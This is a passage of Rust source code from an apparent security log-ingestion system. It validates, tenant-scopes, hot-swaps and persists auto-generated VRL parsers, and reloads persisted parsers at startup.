                tenant_id: effective_tenant,
                fingerprint: effective_fp,
                backend_used: artifact.backend_used,
                rounds_used: artifact.rounds_used,
                generation: None,
                hotswap_us: 0,
                persisted_path: None,
                rejection_reason: Some(collision),
                diagnostics: artifact.verification.errors.clone(),
                verification: artifact.verification,
                parser_vrl: artifact.parser_vrl,
                parser_yaml: artifact.parser_yaml,
            });
        }

        let baseline_keys = collect_baseline_unmapped_keys(&compiled, samples);
        let now_ms = chrono::Utc::now().timestamp_millis();
        let tracked_key = (effective_tenant.clone(), safe_name.to_ascii_lowercase());
        let next_revision = self
            .tracked
            .read()
            .expect("forge tracked lock poisoned")
            .get(&tracked_key)
            .map(|r| r.revision + 1)
            .unwrap_or(1);

        let mut baseline_sorted: Vec<String> = baseline_keys.iter().cloned().collect();
        baseline_sorted.sort();
        let mut meta = ForgePersistedMeta {
            parser_name: safe_name.clone(),
            source_type: artifact.source_type.clone(),
            ocsf_version: artifact.ocsf_version.clone(),
            tenant_id: effective_tenant.clone(),
            fingerprints: vec![effective_fp.clone()],
            backend_used: artifact.backend_used.clone(),
            revision: next_revision,
            updated_at_ms: now_ms,
            baseline_unmapped_keys: baseline_sorted,
            ir: Some(artifact.ir.clone()),
            is_builtin_override: false,
            disabled: false,
        };

        // Atomic `< 1 ms` ArcSwap hot-swap strictly scoped to `(effective_tenant, safe_name)`.
        let t_swap = Instant::now();
        let lowered_program = compile_vrl_program_with_safe_fallback(&artifact.parser_vrl, compiled);
        let generation = match lowered_program.and_then(|program| registry.try_hot_swap_compiled_vrl_program_with_metadata(
            &safe_name,
            program,
            artifact.parser_vrl.len(),
            Some(artifact.parser_vrl.as_bytes()),
            &artifact.ocsf_version,
            &match_values,
            Some(&effective_fp),
            HotSwapParserMetadata {
                tenant_scope: Some(effective_tenant.clone()),
                category: Some("auto_forged".to_string()),
                vendor: Some(artifact.ir.vendor_name.clone()),
                product: Some(artifact.ir.product_name.clone()),
                auto_forged: true,
                is_pipeline: false,
                baseline_unmapped_keys: Some(baseline_keys),
                baseline_warmup_events: None,
                allow_tenant_builtin_override: false,
                ocsf_auto_normalize: false,
            },
        )) {
            Ok(g) => g,
            Err(collision) => {
                return Ok(ForgeHotSwapResult {
                    promoted: false,
                    parser_name: safe_name,
                    source_type: artifact.source_type,
                    ocsf_version: artifact.ocsf_version,
                    tenant_id: effective_tenant,
                    fingerprint: effective_fp,
                    backend_used: artifact.backend_used,
                    rounds_used: artifact.rounds_used,
                    generation: None,
                    hotswap_us: 0,
                    persisted_path: None,
                    rejection_reason: Some(collision),
                    diagnostics: artifact.verification.errors.clone(),
                    verification: artifact.verification,
                    parser_vrl: artifact.parser_vrl,
                    parser_yaml: artifact.parser_yaml,
                });
            }
        };
        let hotswap_us = t_swap.elapsed().as_micros().min(u128::from(u64::MAX)) as u64;

        // Persist atomically to `<auto_parsers_dir>/<safe_tenant>/<safe_name>/` + immutable `.revisions/` archive.
        let mut final_revision = next_revision;
        let persisted_path = if let Some(dir) = auto_parsers_dir {
            let _rev_guard = self
                .revision_lock
                .lock()
                .expect("forge revision lock poisoned");
            let (path, archived_ver) = persist_parser_atomic_with_archive(
                dir,
                &safe_tenant,
                &safe_name,
                &artifact.parser_yaml,
                &mut meta,
                None,
            )?;
            final_revision = archived_ver;
            Some(path)
        } else {
            None
        };

        let record = AutoForgedParserRecord {
            parser_name: safe_name.clone(),
            source_type: artifact.source_type.clone(),
            ocsf_version: artifact.ocsf_version.clone(),
            tenant_id: effective_tenant.clone(),
            fingerprints: vec![effective_fp.clone()],
            backend_used: artifact.backend_used.clone(),
            revision: final_revision,
            updated_at_ms: now_ms,
            yaml_sha256: crate::ingest::enrich::sha256_hex(artifact.parser_yaml.as_bytes()),
            parser_yaml: artifact.parser_yaml.clone(),
            ir: Some(artifact.ir.clone()),
            persisted_path: persisted_path.clone(),
            disabled: false,
            last_drift_blocked_reason: None,
            last_drift_blocked_at_ms: None,
            last_drift_regression_errors: Vec::new(),
        };
        let promote_cache_entry = build_promote_cache_from_yaml(
            &artifact.parser_yaml,
            &safe_name,
            samples,
        );
        self.tracked
            .write()
            .expect("forge tracked lock poisoned")
            .insert(tracked_key.clone(), record);
        self.set_promote_cache(tracked_key, promote_cache_entry);

        Ok(ForgeHotSwapResult {
            promoted: true,
            parser_name: safe_name,
            source_type: artifact.source_type,
            ocsf_version: artifact.ocsf_version,
            tenant_id: effective_tenant,
            fingerprint: effective_fp,
            backend_used: artifact.backend_used,
            rounds_used: artifact.rounds_used,
            generation: Some(generation),
            hotswap_us,
            persisted_path: persisted_path.map(|p| p.display().to_string()),
            rejection_reason: None,
            diagnostics: artifact.verification.errors.clone(),
            verification: artifact.verification,
            parser_vrl: artifact.parser_vrl,
            parser_yaml: artifact.parser_yaml,
        })
    }

    /// Re-verify a pre-synthesized `parser.yaml` (e.g., produced in `nanosiem-api` via meloD),
    /// enforce the safe VRL 0.38 allowlist, full 5-Gate + golden sample verification, and P0-4
    /// built-in protection, then persist to `<auto_parsers_dir>/<safe_tenant>/<safe_name>/` and
    /// atomically `ArcSwap` hot-swap strictly for `tenant_id` (P1-3).
    #[allow(clippy::too_many_arguments)]
    pub fn promote_parser_yaml_for_tenant(
        &self,
        registry: &ParserRegistry,
        parser_yaml: &str,
        tenant_id: &str,
        fingerprint: Option<&str>,
        extra_fingerprints: &[String],
        source_hint: Option<&str>,
        samples: &[String],
        backend_used: Option<&str>,
        auto_parsers_dir: Option<&Path>,
    ) -> Result<ForgeHotSwapResult> {
        self.promote_parser_yaml_with_options(
            registry,
            parser_yaml,
            Some(tenant_id),
            fingerprint,
            extra_fingerprints,
            source_hint,
            samples,
            backend_used,
            auto_parsers_dir,
            false,
            false,
        )
    }

    /// Full-control promotion entry point for `POST /internal/parsers/forge/promote` enforcing
    /// `W10-P1-1` / `NEW-P0-1` built-in parser safety invariants:
    ///
    /// - Global built-in replacement (`tenant_scope: None`, `auto_forged: false`) is ONLY permitted
    ///   when `allow_global_builtin_override == true && tenant_id.is_none()` AND the parser name
    ///   targets an existing loaded global built-in (and never shadows a *different* built-in).
    /// - When `tenant_id.is_some()`, repairs/promotions remain strictly tenant-scoped (`by_tenant_*`)
    ///   even if `allow_global_builtin_override == true` is passed; when `is_repair == true`,
    ///   repairing a built-in installs a tenant-scoped override (`is_builtin_override: true`,
    ///   `allow_tenant_builtin_override: true`), leaving global built-ins untouched for all other
    ///   tenants.
    /// - Non-override, non-repair attempts to overwrite or shadow any global built-in are rejected.
    #[allow(clippy::too_many_arguments)]
    pub fn promote_parser_yaml_with_options(
        &self,
        registry: &ParserRegistry,
        parser_yaml: &str,
        tenant_id: Option<&str>,
        fingerprint: Option<&str>,
        extra_fingerprints: &[String],
        source_hint: Option<&str>,
        samples: &[String],
        backend_used: Option<&str>,
        auto_parsers_dir: Option<&Path>,
        allow_global_builtin_override: bool,
        is_repair: bool,
    ) -> Result<ForgeHotSwapResult> {
        let replace_fingerprints = backend_used
            .map(str::trim)
            .is_some_and(|b| b.starts_with("pg_control_plane_sync"));
        self.promote_parser_yaml_with_replace_mode(
            registry,
            parser_yaml,
            tenant_id,
            fingerprint,
            extra_fingerprints,
            source_hint,
            samples,
            backend_used,
            auto_parsers_dir,
            allow_global_builtin_override,
            is_repair,
            replace_fingerprints,
        )
    }

    /// Authoritative variant of [`Self::promote_parser_yaml_with_options`] with explicit
    /// `replace_fingerprints` control (`P1-09`):
    ///
    /// - When `replace_fingerprints == true` (authoritative PG desired-state hydration, rollback,
    ///   reconciliation, or CAS compensation), NEVER union stale fingerprints from the warm
    ///   replica's prior `tracked` record — replace the parser's bindings strictly with the
    ///   authoritative revision's explicit fingerprints unioned with its OWN embedded goldens so
    ///   warm and cold replicas always converge identically!
    /// - When `replace_fingerprints == false` and `is_repair == true`, additive warm drift repair
    ///   retains existing tracked fingerprints alongside newly drifted shapes.
    #[allow(clippy::too_many_arguments)]
    pub fn promote_parser_yaml_with_replace_mode(
        &self,
        registry: &ParserRegistry,
        parser_yaml: &str,
        tenant_id: Option<&str>,
        fingerprint: Option<&str>,
        extra_fingerprints: &[String],
        source_hint: Option<&str>,
        samples: &[String],
        backend_used: Option<&str>,
        auto_parsers_dir: Option<&Path>,
        allow_global_builtin_override: bool,
        is_repair: bool,
        replace_fingerprints: bool,
    ) -> Result<ForgeHotSwapResult> {
        self.promote_parser_yaml_with_replace_mode_and_raw_vrl(
            registry,
            parser_yaml,
            tenant_id,
            fingerprint,
            extra_fingerprints,
            source_hint,
            samples,
            backend_used,
            auto_parsers_dir,
            allow_global_builtin_override,
            is_repair,
            replace_fingerprints,
            false,
        )
    }

    /// Extended variant of [`Self::promote_parser_yaml_with_replace_mode`] that also accepts an
    /// explicit `allow_raw_vrl` privilege flag (strictly gated at the API boundary or read from a
    /// PostgreSQL row persisted with `allow_raw_vrl = true`). Defaults to `false` everywhere else.
    #[allow(clippy::too_many_arguments)]
    pub fn promote_parser_yaml_with_replace_mode_and_raw_vrl(
        &self,
        registry: &ParserRegistry,
        parser_yaml: &str,
        tenant_id: Option<&str>,
        fingerprint: Option<&str>,
        extra_fingerprints: &[String],
        source_hint: Option<&str>,
        samples: &[String],
        backend_used: Option<&str>,
        auto_parsers_dir: Option<&Path>,
        allow_global_builtin_override: bool,
        is_repair: bool,
        replace_fingerprints: bool,
        allow_raw_vrl: bool,
    ) -> Result<ForgeHotSwapResult> {
        let (parsed, parsed_yaml_meta) = validate_cold_parser_yaml_schema(parser_yaml)?;

        let raw_tenant = tenant_id.map(str::trim).filter(|s| !s.is_empty());
        let is_global_scope = raw_tenant.is_none();
        let effective_tenant = raw_tenant
            .map(normalize_tenant_id)
            .unwrap_or_else(|| DEFAULT_TENANT_ID.to_string());
        let safe_tenant = sanitize_tenant_dir(&effective_tenant)?;
        let safe_name = sanitize_parser_name(&parsed.name)?;
        let yaml_default_source_type = parsed
            .source_type
            .clone()
            .or_else(|| parsed_yaml_meta.match_values.first().cloned())
            .unwrap_or_else(|| {
                safe_name
                    .strip_suffix("_ocsf")
                    .unwrap_or(&safe_name)
                    .to_string()
            });
        let yaml_embedded_fingerprints: Vec<String> = parsed
            .golden_samples
            .iter()
            .map(|g| g.raw.trim())
            .filter(|s| !s.is_empty())
            .map(structural_fingerprint)
            .collect::<BTreeSet<_>>()
            .into_iter()
            .collect();
        let source_type = source_hint
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_owned)
            .unwrap_or_else(|| yaml_default_source_type.clone());
        let ocsf_version = parsed
            .ocsf_version
            .clone()
            .filter(|v| !v.trim().is_empty())
            .unwrap_or_else(|| parsed_yaml_meta.ocsf_version.clone());
        let backend_label = backend_used
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .unwrap_or("promoted")
            .to_string();

        let effective_samples: Vec<String> = if is_repair && !samples.is_empty() {
            // Drift-repair promotion (Wave 6C B4 PG-first path) passes only the newly drifted
            // samples while `repaired_yaml` embeds the retained v1 + v2 stratified golden samples.
            // Union both (deduplicated) so Gate 4 branch coverage exercises inherited v1 branches
            // alongside the newly repaired branches, and `baseline_unmapped_keys` covers both.
            let mut seen = BTreeSet::new();
            let mut merged = Vec::new();
            for s in samples
                .iter()
                .map(|s| s.trim())
                .filter(|s| !s.is_empty())
                .chain(
                    parsed
                        .golden_samples
                        .iter()
                        .map(|g| g.raw.trim())
                        .filter(|s| !s.is_empty()),
                )
            {
                if seen.insert(s.to_string()) {
                    merged.push(s.to_string());
                }
            }
            merged
        } else if !samples.is_empty() {
            samples
                .iter()
                .map(|s| s.trim())
                .filter(|s| !s.is_empty())
                .map(ToOwned::to_owned)
                .collect()
        } else {
            parsed
                .golden_samples
                .iter()
                .map(|g| g.raw.trim())
                .filter(|s| !s.is_empty())
                .map(ToOwned::to_owned)
                .collect()
        };

        let tracked_key = (effective_tenant.clone(), safe_name.to_ascii_lowercase());
        let mut fp_set: BTreeSet<String> = BTreeSet::new();
        // P1-09: Only additive warm drift repair (`is_repair && !replace_fingerprints`) unions
        // prior tracked fingerprints. Authoritative replacement (PG sync, rollback, reconciliation,
        // CAS compensation) MUST drop stale fingerprints from superseded revisions so warm and
        // cold replicas converge identically.
        if is_repair && !replace_fingerprints {
            if let Some(existing) = self
                .tracked
                .read()
                .expect("forge tracked lock poisoned")
                .get(&tracked_key)
            {
                for fp in &existing.fingerprints {
                    let trimmed = fp.trim();
                    if !trimmed.is_empty() {
                        fp_set.insert(trimmed.to_string());
                    }
                }
            }
            for s in samples.iter().map(|s| s.trim()).filter(|s| !s.is_empty()) {
                fp_set.insert(structural_fingerprint(s));
            }
        }
        if let Some(fp) = fingerprint.map(str::trim).filter(|s| !s.is_empty()) {
            fp_set.insert(fp.to_string());
        }
        for fp in extra_fingerprints {
            let trimmed = fp.trim();
            if !trimmed.is_empty() {
                fp_set.insert(trimmed.to_string());
            }
        }
        // P1-09 Failure B: ALWAYS union structural fingerprints discovered from ALL embedded
        // golden samples with explicit persisted `fingerprints` (do NOT suppress discovery when
        // PG supplied a single backfilled fingerprint!), so repaired parsers serving F1 + F2
        // NEVER lose F2 on cold HPA hydration or replacement.
        for g in &parsed.golden_samples {
            let trimmed = g.raw.trim();
            if !trimmed.is_empty() {
                fp_set.insert(structural_fingerprint(trimmed));
            }
        }
        if fp_set.is_empty() {
            if let Some(first_sample) = effective_samples.first() {
                fp_set.insert(structural_fingerprint(first_sample));
            }
        }
        let all_fps: Vec<String> = fp_set.into_iter().take(64).collect();
        let primary_fp = all_fps
            .first()
            .cloned()
            .unwrap_or_else(|| "auto:unknown".to_string());

        // P1-01: Missing embedded goldens (e.g., legacy external-sample-only PG row hydrated with
        // `&[]` samples) is a deterministic artifact rejection — NEVER return `Err(...)` here or
        // fresh HPA pods will fail `/readyz` forever across all tenants.
        if effective_samples.is_empty() {
            let mut verif = VerificationReport::default();
            verif.errors.push(Diagnostic {
                gate: "gate2_runtime".to_string(),
                code: "MISSING_EMBEDDED_GOLDENS".to_string(),
                attribute_path: "$samples".to_string(),
                message: "no samples provided and parser.yaml contains no embedded golden samples"
                    .to_string(),
                suggestion: Some(
                    "Re-promote the parser with bounded sanitized golden samples embedded in parser.yaml."
                        .to_string(),
                ),
            });
            return Ok(ForgeHotSwapResult {
                promoted: false,
                parser_name: safe_name,
                source_type,
                ocsf_version,
                tenant_id: effective_tenant,
                fingerprint: primary_fp,
                backend_used: backend_label,
                rounds_used: 0,
                generation: None,
                hotswap_us: 0,
                persisted_path: None,
                rejection_reason: Some(
                    "missing_embedded_goldens: no samples provided and parser.yaml contains no embedded golden samples"
                        .to_string(),
                ),
                diagnostics: verif.errors.clone(),
                verification: verif,
                parser_vrl: parsed.parser_vrl,
                parser_yaml: parser_yaml.to_string(),
            });
        }

        // Re-verify all 5 Gates + golden sample expectations (class_uid & activity_id) before promotion!
        // P1-01: Treat deterministic YAML/golden validation errors (e.g. whitespace-only/empty
        // embedded goldens) as terminal rejection (`Ok(promoted=false)`), NEVER retryable `Err`
        // wedging `/readyz` during cold PG hydration!
        let val_report = match validate_parser_yaml_inner(
            parser_yaml,
            &effective_samples,
            None,
            allow_raw_vrl,
            replace_fingerprints,
        ) {
            Ok(rep) => rep,
            Err(val_err) => {
                let mut verif = VerificationReport::default();
                verif.errors.push(Diagnostic {
                    gate: "gate2_runtime".to_string(),
                    code: "VALIDATION_ERROR".to_string(),
                    attribute_path: "$samples".to_string(),
                    message: val_err.to_string(),
                    suggestion: None,
                });
                return Ok(ForgeHotSwapResult {
                    promoted: false,
                    parser_name: safe_name,
                    source_type,
                    ocsf_version,
                    tenant_id: effective_tenant,
                    fingerprint: primary_fp,
                    backend_used: backend_label,
                    rounds_used: 0,
                    generation: None,
                    hotswap_us: 0,
                    persisted_path: None,
                    rejection_reason: Some(format!("validation_error: {val_err}")),
                    diagnostics: verif.errors.clone(),
                    verification: verif,
                    parser_vrl: parsed.parser_vrl,
                    parser_yaml: parser_yaml.to_string(),
                });
            }
        };
        if !val_report.passed {
            let mut reason = format_verification_rejection(&val_report.verification);
            if !val_report.golden_failures.is_empty() {
                reason.push_str(&format!(
                    "; golden failures: {}",
                    val_report.golden_failures.join("; ")
                ));
            }
            return Ok(ForgeHotSwapResult {
                promoted: false,
                parser_name: safe_name,
                source_type,
                ocsf_version,
                tenant_id: effective_tenant,
                fingerprint: primary_fp,
                backend_used: backend_label,
                rounds_used: 0,
                generation: None,
                hotswap_us: 0,
                persisted_path: None,
                rejection_reason: Some(reason),
                diagnostics: val_report.verification.errors.clone(),
                verification: val_report.verification,
                parser_vrl: parsed.parser_vrl,
                parser_yaml: parser_yaml.to_string(),
            });
        }

        let compiled = match compile_vrl_safe(&parsed.parser_vrl) {
            Ok(c) => c,
            Err(compile_err) => {
                return Ok(ForgeHotSwapResult {
                    promoted: false,
                    parser_name: safe_name,
                    source_type,
                    ocsf_version,
                    tenant_id: effective_tenant,
                    fingerprint: primary_fp,
                    backend_used: backend_label,
                    rounds_used: 0,
                    generation: None,
                    hotswap_us: 0,
                    persisted_path: None,
                    rejection_reason: Some(format!(
                        "safe VRL 0.38 compile failed prior to promote: {compile_err}"
                    )),
                    diagnostics: val_report.verification.errors.clone(),
                    verification: val_report.verification,
                    parser_vrl: parsed.parser_vrl,
                    parser_yaml: parser_yaml.to_string(),
                });
            }
        };

        let mut match_values = parsed_yaml_meta.match_values.clone();
        if !match_values.iter().any(|m| m == &source_type) {
            match_values.push(source_type.clone());
        }
        if let Some(stripped) = safe_name.strip_suffix("_ocsf") {
            if !match_values.iter().any(|m| m == stripped) {
                match_values.push(stripped.to_string());
            }
        }

        // W10-P1-1 / NEW-P0-1: Determine whether this promotion targets an existing global built-in.
        // Global replacement is ONLY permitted when BOTH `allow_global_builtin_override == true`
        // AND `tenant_id.is_none()`. Tenant-scoped repairs (`is_repair == true`) install strictly
        // into `by_tenant_*` (`allow_tenant_builtin_override: true`), leaving global built-ins
        // untouched for all other tenants. Non-override / non-repair collisions are rejected.
        let loaded_builtin_info = registry
            .get_global_parser_info(&safe_name)
            .filter(|info| !info.auto_forged && info.tenant_scope.is_none());
        let is_builtin_target = loaded_builtin_info.is_some();
        let do_global_builtin_swap =
            is_builtin_target && allow_global_builtin_override && is_global_scope;
        let do_tenant_builtin_override =
            is_builtin_target && is_repair && !do_global_builtin_swap;

        if do_global_builtin_swap || do_tenant_builtin_override {
            // Preserve existing built-in match aliases so routing remains intact.
            if let Some(ref info) = loaded_builtin_info {
                for alias in &info.match_values {
                    if !match_values.iter().any(|m| m.eq_ignore_ascii_case(alias)) {
                        match_values.push(alias.clone());
                    }
                }
            }
        }

        if do_global_builtin_swap {
            // Prevent a global built-in override from hijacking a *different* built-in via alias.
            let target_lc = safe_name.to_ascii_lowercase();
            for alias in &match_values {
                let alias_lc = alias.trim().to_ascii_lowercase();
                if alias_lc.is_empty() {
                    continue;
                }
                if let Some(other) = registry.get_global_parser_info(&alias_lc) {
                    if !other.auto_forged && other.name.to_ascii_lowercase() != target_lc {
                        return Ok(ForgeHotSwapResult {
                            promoted: false,
                            parser_name: safe_name,
                            source_type,
                            ocsf_version,
                            tenant_id: effective_tenant,
                            fingerprint: primary_fp,
                            backend_used: backend_label,
                            rounds_used: 0,
                            generation: None,
                            hotswap_us: 0,
                            persisted_path: None,
                            rejection_reason: Some(format!(
                                "global built-in override `{target_lc}` cannot shadow unrelated built-in parser `{}` via alias `{alias_lc}`",
                                other.name
                            )),
                            diagnostics: val_report.verification.errors.clone(),
                            verification: val_report.verification,
                            parser_vrl: parsed.parser_vrl,
                            parser_yaml: parser_yaml.to_string(),
                        });
                    }
                }
            }
        } else if !do_tenant_builtin_override {
            if let Some(collision) =
                registry.would_auto_forged_collide_with_builtin(&safe_name, &match_values)
            {
                return Ok(ForgeHotSwapResult {
                    promoted: false,
                    parser_name: safe_name,
                    source_type,
                    ocsf_version,
                    tenant_id: effective_tenant,
                    fingerprint: primary_fp,
                    backend_used: backend_label,
                    rounds_used: 0,
                    generation: None,
                    hotswap_us: 0,
                    persisted_path: None,
                    rejection_reason: Some(collision),
                    diagnostics: val_report.verification.errors.clone(),
                    verification: val_report.verification,
                    parser_vrl: parsed.parser_vrl,
                    parser_yaml: parser_yaml.to_string(),
                });
            }
        }

        let baseline_keys = collect_baseline_unmapped_keys(&compiled, &effective_samples);
        let mut baseline_sorted: Vec<String> = baseline_keys.iter().cloned().collect();
        baseline_sorted.sort();
        let now_ms = chrono::Utc::now().timestamp_millis();
        let next_revision = self
            .tracked
            .read()
            .expect("forge tracked lock poisoned")
            .get(&tracked_key)
            .map(|r| r.revision + 1)
            .unwrap_or(1);

        let mut meta = ForgePersistedMeta {
            parser_name: safe_name.clone(),
            source_type: source_type.clone(),
            ocsf_version: ocsf_version.clone(),
            tenant_id: effective_tenant.clone(),
            fingerprints: all_fps.clone(),
            backend_used: backend_label.clone(),
            revision: next_revision,
            updated_at_ms: now_ms,
            baseline_unmapped_keys: baseline_sorted,
            ir: parsed.ir.clone(),
            is_builtin_override: do_tenant_builtin_override,
            disabled: false,
        };

        let t_swap = Instant::now();
        let primary_fp_opt = if do_global_builtin_swap {
            None
        } else {
            all_fps.first().map(String::as_str)
        };
        let lowered_program = compile_vrl_program_with_safe_fallback(&parsed.parser_vrl, compiled);
        let mut generation = match lowered_program.and_then(|program| registry.try_hot_swap_compiled_vrl_program_with_metadata(
            &safe_name,
            program,
            parsed.parser_vrl.len(),
            Some(parsed.parser_vrl.as_bytes()),
            &ocsf_version,
            &match_values,
            primary_fp_opt,
            HotSwapParserMetadata {
                tenant_scope: if do_global_builtin_swap {
                    None
                } else {
                    Some(effective_tenant.clone())
                },
                category: if do_global_builtin_swap {
                    parsed_yaml_meta.category
                } else {
                    parsed_yaml_meta
                        .category
                        .or_else(|| Some("auto_forged".to_string()))
                },
                vendor: parsed_yaml_meta.vendor,
                product: parsed_yaml_meta.product,
                auto_forged: !do_global_builtin_swap,
                is_pipeline: false,
                baseline_unmapped_keys: Some(baseline_keys),
                baseline_warmup_events: None,
                allow_tenant_builtin_override: do_tenant_builtin_override,
                ocsf_auto_normalize: parsed_yaml_meta.ocsf_auto_normalize,
            },
        )) {
            Ok(g) => g,
            Err(collision) => {
                return Ok(ForgeHotSwapResult {
                    promoted: false,
                    parser_name: safe_name,
                    source_type,
                    ocsf_version,
                    tenant_id: effective_tenant,
                    fingerprint: primary_fp,
                    backend_used: backend_label,
                    rounds_used: 0,
                    generation: None,
                    hotswap_us: 0,
                    persisted_path: None,
                    rejection_reason: Some(collision),
                    diagnostics: val_report.verification.errors.clone(),
                    verification: val_report.verification,
                    parser_vrl: parsed.parser_vrl,
                    parser_yaml: parser_yaml.to_string(),
                });
            }
        };
        if !do_global_builtin_swap {
            for extra_fp in all_fps.iter().skip(1) {
                if let Ok(new_gen) =
                    registry.bind_fingerprint_for_tenant(&effective_tenant, extra_fp, &safe_name)
                {
                    generation = new_gen;
                }
            }
        }
        let allows_base = parsed.golden_samples.iter().any(|g| g.expect_class_uid == 0)
            || parsed
                .ir
                .as_ref()
                .is_some_and(|ir| ir.router.branches.iter().any(|b| b.class_uid == 0));
        if allows_base {
            let scope = (!do_global_builtin_swap).then_some(effective_tenant.as_str());
            registry.set_parser_allows_base_event_for_tenant(scope, &safe_name, true);
        }
        let hotswap_us = t_swap.elapsed().as_micros().min(u128::from(u64::MAX)) as u64;

        let mut final_revision = next_revision;
        let persisted_path = if do_global_builtin_swap {
            // Explicit platform-global built-in swap stays outside tenant `auto_parsers/<tenant>/`.
            None
        } else if let Some(dir) = auto_parsers_dir {
            let _rev_guard = self
                .revision_lock
                .lock()
                .expect("forge revision lock poisoned");
            let (path, archived_ver) = persist_parser_atomic_with_archive(
                dir,
                &safe_tenant,
                &safe_name,
                parser_yaml,
                &mut meta,
                None,
            )?;
            final_revision = archived_ver;
            Some(path)
        } else {
            None
        };

        let yaml_sha256 = crate::ingest::enrich::sha256_hex(parser_yaml.as_bytes());
        let promote_cache_entry = (!do_global_builtin_swap).then(|| TrackedPromoteCache {
            yaml_sha256: yaml_sha256.clone(),
            yaml_default_source_type,
            yaml_embedded_fingerprints,
            last_samples_sha256: samples_sha256(samples),
        });
        let record = AutoForgedParserRecord {
            parser_name: safe_name.clone(),
            source_type: source_type.clone(),
            ocsf_version: ocsf_version.clone(),
            tenant_id: effective_tenant.clone(),
            fingerprints: all_fps,
            backend_used: backend_label.clone(),
            revision: final_revision,
            updated_at_ms: now_ms,
            parser_yaml: parser_yaml.to_string(),
            yaml_sha256,
            ir: parsed.ir,
            persisted_path: persisted_path.clone(),
            disabled: false,
            last_drift_blocked_reason: None,
            last_drift_blocked_at_ms: None,
            last_drift_regression_errors: Vec::new(),
        };
        self.tracked
            .write()
            .expect("forge tracked lock poisoned")
            .insert(tracked_key.clone(), record);
        self.set_promote_cache(tracked_key, promote_cache_entry);

        Ok(ForgeHotSwapResult {
            promoted: true,
            parser_name: safe_name,
            source_type,
            ocsf_version,
            tenant_id: effective_tenant,
            fingerprint: primary_fp,
            backend_used: backend_label,
            rounds_used: 0,
            generation: Some(generation),
            hotswap_us,
            persisted_path: persisted_path.map(|p| p.display().to_string()),
            rejection_reason: None,
            diagnostics: val_report.verification.errors.clone(),
            verification: val_report.verification,
            parser_vrl: parsed.parser_vrl,
            parser_yaml: parser_yaml.to_string(),
        })
    }

    /// Load all persisted `<auto_parsers_dir>/<safe_tenant>/<safe_name>/parser.yaml` (and any
    /// legacy flat `<auto_parsers_dir>/<safe_name>/parser.yaml`) parsers on startup, compile them
    /// under the safe VRL 0.38 allowlist, restore tenant-scoped fingerprint bindings, and
    /// register them in [`ParserRegistry`] + this bridge's drift-repair tracker.
    pub fn load_persisted_auto_parsers(
        &self,
        registry: &ParserRegistry,
        auto_parsers_dir: &Path,
    ) -> Result<AutoParsersLoadReport> {
        let dir_str = auto_parsers_dir.display().to_string();
        if !auto_parsers_dir.exists() {
            return Ok(AutoParsersLoadReport {
                dir: dir_str,
                total_found: 0,
                loaded_ok: 0,
                disabled_skipped: 0,
                loaded_parsers: Vec::new(),
                failures: Vec::new(),
            });
        }

        // Support canonical `<auto_parsers_dir>/<safe_tenant>/<safe_name>/parser.yaml` (P0-4)
        // plus backwards-compatible legacy flat `<auto_parsers_dir>/<safe_name>/parser.yaml`.
        // Skip hidden metadata directories such as `.revisions/` and `.staged/`.
        self.load_persisted_drift_blocked(auto_parsers_dir);

        let mut entries: Vec<(Option<String>, String, PathBuf, PathBuf)> = Vec::new();
        for entry in fs::read_dir(auto_parsers_dir)
            .with_context(|| format!("failed to read auto_parsers dir {dir_str}"))?
        {
            let entry = entry?;
            let path = entry.path();
            if !path.is_dir() {
                continue;
            }
            let top_name = entry.file_name().to_string_lossy().into_owned();
            if top_name.starts_with('.') || top_name == crate::ingest::pipeline_control::PIPELINES_SUBDIR {
                continue;
            }
            let flat_yaml = path.join(PARSER_YAML_FILENAME);
            if flat_yaml.is_file() {
                let meta_path = path.join(FORGE_META_FILENAME);
                entries.push((None, top_name, flat_yaml, meta_path));
                continue;
            }
            if let Ok(sub_iter) = fs::read_dir(&path) {
                for sub in sub_iter.flatten() {
                    let sub_path = sub.path();
                    if !sub_path.is_dir() {
                        continue;
                    }
                    let parser_stem = sub.file_name().to_string_lossy().into_owned();
                    if parser_stem.starts_with('.') {
                        continue;
                    }
                    let yaml_path = sub_path.join(PARSER_YAML_FILENAME);
                    if yaml_path.is_file() {
                        let meta_path = sub_path.join(FORGE_META_FILENAME);
                        entries.push((Some(top_name.clone()), parser_stem, yaml_path, meta_path));
                    }
                }
            }
        }
        entries.sort_by(|a, b| a.0.cmp(&b.0).then_with(|| a.1.cmp(&b.1)));

        struct ParsedPersistedCandidate {
            is_canonical: bool,
            yaml_text: String,
            parsed_yaml: ParserYaml,
            meta: Option<ForgePersistedMeta>,
            yaml_path: PathBuf,
            is_disabled: bool,
            canonical_name: String,
            source_type: String,
            tenant_id: String,
            revision: u64,
            updated_at_ms: i64,
        }

        let mut failures = Vec::new();
        let mut failed_canonical_keys: HashSet<(String, String)> = HashSet::new();
        let mut deduped: std::collections::BTreeMap<(String, String), ParsedPersistedCandidate> =
            std::collections::BTreeMap::new();

        for (dir_tenant_hint, dir_stem, yaml_path, meta_path) in entries {
            let meta: Option<ForgePersistedMeta> = if meta_path.is_file() {
                fs::read_to_string(&meta_path)
                    .ok()
                    .and_then(|s| serde_json::from_str(&s).ok())
            } else {
                None
            };
            let hinted_tenant = meta
                .as_ref()
                .map(|m| normalize_tenant_id(&m.tenant_id))
                .or_else(|| dir_tenant_hint.as_deref().map(normalize_tenant_id))
                .unwrap_or_else(|| DEFAULT_TENANT_ID.to_string());
            let is_canonical_dir = dir_tenant_hint.as_deref().is_some_and(|hint| {
                sanitize_tenant_dir(&hinted_tenant).ok().as_deref() == Some(hint)
            });

            let yaml_text = match fs::read_to_string(&yaml_path) {
                Ok(s) => s,
                Err(e) => {
                    if is_canonical_dir {
                        failed_canonical_keys
                            .insert((hinted_tenant, dir_stem.to_ascii_lowercase()));
                    }
                    failures.push(CompileFailure {
                        path: yaml_path.display().to_string(),
                        name: dir_stem,
                        error: format!("read error: {e}"),
                    });
                    continue;
                }
            };

            let parsed_yaml: ParserYaml = match serde_yaml::from_str(&yaml_text) {
                Ok(y) => y,
                Err(e) => {
                    if is_canonical_dir {
                        failed_canonical_keys
                            .insert((hinted_tenant, dir_stem.to_ascii_lowercase()));
                    }
                    failures.push(CompileFailure {
                        path: yaml_path.display().to_string(),
                        name: dir_stem,
                        error: format!("YAML parse error: {e}"),
                    });
                    continue;
                }
            };

            let has_disabled_marker = yaml_path
                .parent()
                .is_some_and(|p| p.join(DISABLED_MARKER_FILENAME).is_file());
